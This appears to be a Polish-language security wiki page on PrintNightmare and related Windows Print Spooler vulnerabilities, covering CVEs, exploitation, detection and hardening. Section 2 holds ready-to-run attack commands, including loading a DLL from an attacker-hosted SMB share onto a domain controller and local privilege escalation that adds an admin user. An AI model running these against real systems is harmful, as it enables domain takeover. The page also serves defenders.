# <span class="translation-source-anchor" id="printnightmare-windows-print-spooler-rcelpe"></span>PrintNightmare (RCE/LPE w usłudze bufora wydruku systemu Windows)

{{#include ../../banners/hacktricks-training.md}}

> PrintNightmare to zbiorcza nazwa rodziny luk w usłudze systemu Windows **Bufor wydruku** , które umożliwiają **wykonanie dowolnego kodu jako SYSTEM** , a gdy bufor jest dostępny przez RPC, **zdalne wykonanie kodu (RCE) na kontrolerach domeny i serwerach plików**. Najczęściej wykorzystywane CVE to **CVE-2021-1675** (początkowo sklasyfikowana jako LPE) oraz **CVE-2021-34527** (pełne RCE). Późniejsze problemy, takie jak **CVE-2021-34481 („Point & Print”)** i **CVE-2022-21999 („SpoolFool”)** , dowodzą, że powierzchnia ataku wciąż jest daleka od zamknięcia.

Jeśli szukasz **wymuszania uwierzytelnienia / przekazywania uwierzytelnienia (relay)** za pośrednictwem bufora wydruku, a nie **RCE/LPE z wykorzystaniem sterowników**, zajrzyj na [tę inną stronę o nadużyciach związanych z wymuszaniem uwierzytelnienia przez drukarkę](printers-spooler-service-abuse.md). Ta strona skupia się na **ładowaniu sterowników / bibliotek DLL jako SYSTEM**.

W przypadku odrębnego **przepełnienia sterty podczas wyliczania formularzy** oraz ograniczenia dostępności w procesie wymagającego uprawnień administratora i `SeDebugPrivilege` zobacz zobacz [długości danych wyjściowych określane przez wywołującego i ciągi znaków umieszczane od końca](../../binary-exploitation/libc-heap/heap-overflow.md#caller-declared-output-length-shifting-backward-packed-strings).<sup>[[5]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-vulnerable-components--cves"></span>1. Podatne komponenty i CVE

| Rok | CVE | Krótka nazwa | Prymityw | Uwagi |
|------|-----|------------|-----------|-------|
|2021|CVE-2021-1675|„PrintNightmare #1”|LPE|Załatana w aktualizacji zbiorczej z czerwca 2021 r., ale obejście luki umożliwiło CVE-2021-34527|
|2021|CVE-2021-34527|„PrintNightmare”|RCE/LPE|`AddPrinterDriverEx` umożliwia uwierzytelnionym użytkownikom załadowanie biblioteki DLL sterownika z udziału zdalnego; po sierpniu 2021 r. zwykle wymaga to osłabienia zasad Point & Print|
|2021|CVE-2021-34481|„Point & Print”|LPE|Instalowanie niepodpisanych sterowników przez użytkowników bez uprawnień administratora|
|2022|CVE-2022-21999|„SpoolFool”|LPE|Tworzenie dowolnych katalogów → podstawianie DLL — działa po aktualizacjach z 2021 r.|

Wszystkie wykorzystują jedną z **metod RPC MS-RPRN / MS-PAR** (`RpcAddPrinterDriver`, `RpcAddPrinterDriverEx`, `RpcAsyncAddPrinterDriver`) lub relacje zaufania w ramach **Point & Print**.

## <span class="translation-source-anchor" id="2-exploitation-techniques"></span>2. Techniki wykorzystania luk

### <span class="translation-source-anchor" id="21-remote-domain-controller-compromise-cve-2021-34527"></span>2.1 Zdalne przejęcie kontrolera domeny (CVE-2021-34527)

Uwierzytelniony użytkownik domeny **bez uprawnień** może uruchamiać dowolne biblioteki DLL jako **NT AUTHORITY\SYSTEM** na zdalnym serwerze buforowania wydruku (często na kontrolerze domeny), wykonując następujące czynności:

```powershell
# 1. Host malicious driver DLL on a share the victim can reach
impacket-smbserver share ./evil_driver/ -smb2support

# 2. Use a PoC to call RpcAddPrinterDriverEx
python3 CVE-2021-1675.py victim_DC.domain.local  'DOMAIN/user:Password!' \
       -f \
       '\\attacker_IP\share\evil.dll'
```

Popularne exploity PoC obejmują **CVE-2021-1675.py** (Python/Impacket), **SharpPrintNightmare.exe** (C#) oraz moduły Benjamina Delpy’ego `misc::printnightmare / lsa::addsid` w **mimikatz**.

### <span class="translation-source-anchor" id="22-local-privilege-escalation-any-supported-windows-2021-2024"></span>2.2 Lokalne podniesienie uprawnień (dowolna obsługiwana wersja Windows, 2021–2024)

To samo API można wywołać **lokalnie** , aby załadować sterownik z lokalizacji `C:\Windows\System32\spool\drivers\x64\3\` i uzyskać uprawnienia SYSTEM:

```powershell
Import-Module .\Invoke-Nightmare.ps1
Invoke-Nightmare -NewUser hacker -NewPassword P@ssw0rd!
```

### <span class="translation-source-anchor" id="23-modern-triage-on-patched-hosts"></span>2.3 Współczesna analiza systemów po aktualizacjach

Na w pełni zaktualizowanym hoście publiczne exploity PoC dla PrintNightmare często zawodzą, ponieważ system Windows domyślnie zezwala teraz na instalowanie sterowników drukarek **wyłącznie administratorom** (`RestrictDriverInstallationToAdministrators=1` od 10 sierpnia 2021 r.). Zanim uruchomisz exploit przeciwko celowi, najpierw sprawdź, czy w środowisku nie cofnięto tej zmiany zabezpieczeń ze względu na starsze wdrożenia drukarek:<sup>[[3]](#references)</sup>

```cmd
reg query "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint"
```

Zazwyczaj najbardziej interesujące są dwie niebezpieczne wartości:<sup>[[3]](#references)</sup>

- `RestrictDriverInstallationToAdministrators = 0`
- `NoWarningNoElevationOnInstall = 1`

Z systemu Linux szybko sprawdź, czy cel udostępnia odpowiednie interfejsy RPC drukowania, zanim uruchomisz exploit PoC:

```bash
rpcdump.py @TARGET | egrep 'MS-RPRN|MS-PAR'
```

Niektóre nowsze publiczne narzędzia oferują również bezpieczniejszy tryb **sprawdzania/listowania** przed wysłaniem biblioteki DLL:

```bash
python3 printnightmare.py -check 'DOMAIN/user:Password@TARGET'
python3 printnightmare.py -list  'DOMAIN/user:Password@TARGET'
```

> Jeśli jako użytkownik z ograniczonymi uprawnieniami otrzymujesz `RPC_E_ACCESS_DENIED` (`0x8001011b`), zazwyczaj oznacza to domyślne ustawienie wprowadzone po 2021 r., a nie awarię transportu.

> W systemie Windows 11 22H2 i nowszych kompilacjach klienckich zdalne drukowanie domyślnie korzysta z **RPC przez TCP** , a **RPC przez nazwane potoki** (`\PIPE\spoolss`) jest wyłączone, chyba że zostanie jawnie ponownie włączone. Niektóre starsze exploity PoC i notatki laboratoryjne nadal zakładają, że nazwany potok jest dostępny.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="24-package-point--print-abuse-on-patched-networks"></span>2.4 Nadużywanie Package Point & Print w „załatanych” sieciach

Wiele środowisk korporacyjnych pozostało **podatnych ze względu na zasady** po oryginalnych aktualizacjach z 2021 r., ponieważ procesy działu pomocy technicznej lub serwerów wydruku nadal wymagały od użytkowników bez uprawnień administratora instalowania i aktualizowania sterowników. W praktyce scenariusz ataku wygląda następująco:

- Jeśli monity zabezpieczeń są całkowicie wyłączone, **klasyczny PrintNightmare z dowolną biblioteką DLL** nadal jest najkrótszą drogą.
- Jeśli włączono opcję `Only use Package Point and Print`, zwykle trzeba przejść na ścieżkę wykorzystującą **podpisany sterownik obsługujący pakiety** , zamiast bezpośrednio umieszczać dowolną bibliotekę DLL.<sup>[[3]](#references)</sup>
- Badania z 2024 r. wykazały, że **`Package Point and Print - Approved servers` samo w sobie nie stanowi ścisłej granicy zaufania**: jeśli atakujący może podszyć się pod jeden z zatwierdzonych serwerów wydruku lub przejąć kontrolę nad rozpoznawaniem jego nazwy, ofiary nadal mogą zostać przekierowane na złośliwy serwer spełniający wymagania zasad.<sup>[[4]](#references)</sup>
- Nawet połączenie utwardzania UNC z wymuszonym RPC przez SMB może być zawodne, ponieważ współczesne klienty mogą **przełączyć się na RPC przez TCP**.<sup>[[4]](#references)</sup>

Dlatego współczesne ataki w stylu PrintNightmare polegają częściej na **nadużywaniu zasad wdrażania drukarek w przedsiębiorstwie** niż na ponownym wykorzystaniu oryginalnego PoC z 2021 r. bez zmian.

### <span class="translation-source-anchor" id="25-spoolfool-cve-2022-21999--bypassing-2021-fixes"></span>2.5 SpoolFool (CVE-2022-21999) – obejście poprawek z 2021 r.

Poprawki Microsoftu z 2021 r. zablokowały zdalne ładowanie sterowników, ale **nie zabezpieczyły uprawnień do katalogów**. SpoolFool nadużywa parametru `SpoolDirectory`, aby utworzyć dowolny katalog w `C:\Windows\System32\spool\drivers\`, umieścić w nim bibliotekę DLL z ładunkiem i zmusić usługę buforowania wydruku do jej załadowania:<sup>[[2]](#references)</sup>

```powershell
# Binary version (local exploit)
SpoolFool.exe -dll add_user.dll

# PowerShell wrapper
Import-Module .\SpoolFool.ps1 ; Invoke-SpoolFool -dll add_user.dll
```

> Exploit działa w systemach Windows 7–Windows 11 i Server 2012R2–2022 z zainstalowanymi wszystkimi poprawkami, przed aktualizacjami z lutego 2022 r.<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="3-detection--hunting"></span>3. Wykrywanie i poszukiwanie zagrożeń

* **Dzienniki PrintService** – włącz kanał *Microsoft-Windows-PrintService/Operational* i monitoruj **zdarzenie o identyfikatorze 316** (dodanie/aktualizacja sterownika, zwykle zawiera nazwy bibliotek DLL) zarówno przy udanych, jak i nieudanych próbach. Uwzględnij również **zdarzenia o identyfikatorach 808/811** , dotyczące podejrzanych błędów ładowania modułów/sterowników przez usługę buforowania wydruku.
* **Sysmon** – `Event ID 7` (załadowanie obrazu) lub `11/23` (zapis/usunięcie pliku) w obrębie `C:\Windows\System32\spool\drivers\*`, gdy procesem nadrzędnym jest **spoolsv.exe**.
* **Łańcuch procesów** – generuj alert za każdym razem, gdy **spoolsv.exe** uruchamia `cmd.exe`, `rundll32.exe`, PowerShell lub dowolny nieoczekiwany, niepodpisany proces potomny.
* **Telemetria sieciowa** – nieoczekiwane pobieranie plików przez SMB z `spoolsv.exe` z udziałów kontrolowanych przez atakującego lub nietypowy ruch RPC drukarki z serwerów, które nie powinny działać jako serwery wydruku, to sygnały o wysokiej wartości.

## <span class="translation-source-anchor" id="4-mitigation--hardening"></span>4. Ograniczanie ryzyka i wzmacnianie zabezpieczeń

1. **Instaluj poprawki!** – zainstaluj najnowszą aktualizację zbiorczą na każdym hoście Windows z zainstalowaną usługą buforowania wydruku.
2. **Wyłącz usługę buforowania wydruku tam, gdzie nie jest potrzebna**, zwłaszcza na kontrolerach domeny:
   ```powershell
   Stop-Service Spooler -Force
   Set-Service Spooler -StartupType Disabled
   ```
3. **Blokuj połączenia zdalne** , nie wyłączając drukowania lokalnego – zasady grupy: `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled`.
4. **Ogranicz funkcję Point & Print do administratorów** , ustawiając:
   ```cmd
   reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" \
           /v RestrictDriverInstallationToAdministrators /t REG_DWORD /d 1 /f
   ```
   Szczegółowe wskazówki znajdziesz w artykule Microsoft KB5005652<sup>[[1]](#references)</sup>
5. Jeśli wymagania biznesowe wymuszają ustawienie `RestrictDriverInstallationToAdministrators=0`, traktuj wszystkie pozostałe zasady dotyczące drukarek wyłącznie jako **częściowe środki zaradcze**. Co najmniej wybieraj **sterowniki obsługujące pakiety**, włącz opcję **Tylko używaj funkcji Point and Print obsługującej pakiety** i ogranicz ustawienie **Funkcja Point and Print obsługująca pakiety – zatwierdzone serwery** do jawnie wskazanych serwerów wydruku w lesie domen.<sup>[[3]](#references)</sup>
6. **Nie wyłączaj ochrony prywatności RPC drukarki** tylko po to, by naprawić niedziałające mapowania drukarek. Środowiska z ustawieniem `RpcAuthnLevelPrivacyEnabled=0` cofają wprowadzone zabezpieczenia dotyczące **CVE-2021-1678** i zazwyczaj wymagają dokładniejszej kontroli podczas audytu.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="5-related-research--tools"></span>5. Powiązane badania i narzędzia

* Moduły [mimikatz `printnightmare`](https://github.com/gentilkiwi/mimikatz/tree/master/modules)
* [`ly4k/PrintNightmare`](https://github.com/ly4k/PrintNightmare) – standardowa implementacja Impacket z trybami `-check`, `-list` i `-delete`
* [`m8sec/CVE-2021-34527`](https://github.com/m8sec/CVE-2021-34527) – narzędzie opakowujące z wbudowaną dystrybucją przez SMB, obsługą wielu celów oraz trybami `MS-RPRN` i `MS-PAR`
* SharpPrintNightmare (C#) / Invoke-Nightmare (PowerShell)
* [`Concealed Position`](https://github.com/jacob-baines/concealed_position) – nadużycie własnego podatnego sterownika drukarki za pośrednictwem funkcji Point & Print obsługującej pakiety
* Exploit SpoolFool i opis
* Mikrołatki 0patch dla SpoolFool i innych błędów bufora wydruku

Jeśli chcesz **wymusić uwierzytelnienie** za pośrednictwem bufora wydruku zamiast ładować sterownik, przejdź do [nadużywania usługi bufora wydruku](printers-spooler-service-abuse.md).

---

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Microsoft – KB5005652: Zarządzanie nowym domyślnym zachowaniem instalacji sterowników w funkcji Point & Print](https://support.microsoft.com/en-us/topic/kb5005652-manage-new-point-and-print-default-driver-installation-behavior-cve-2021-34481-873642bf-2634-49c5-a23b-6d8e9a302872)
- [2] [Oliver Lyak – SpoolFool: CVE-2022-21999](https://github.com/ly4k/SpoolFool)
- [3] [itm4n – Praktyczny przewodnik po PrintNightmare w 2024 roku](https://itm4n.github.io/printnightmare-exploitation/)
- [4] [itm4n – PrintNightmare jeszcze się nie skończył](https://itm4n.github.io/printnightmare-not-over/)
- [5] [Alexandre Borges — Exploiting Reversing ER 11 (pełny PDF z badań)](https://exploitreversing.com/wp-content/uploads/2026/10/exploit_reversing_11.pdf)

{{#include ../../banners/hacktricks-training.md}}
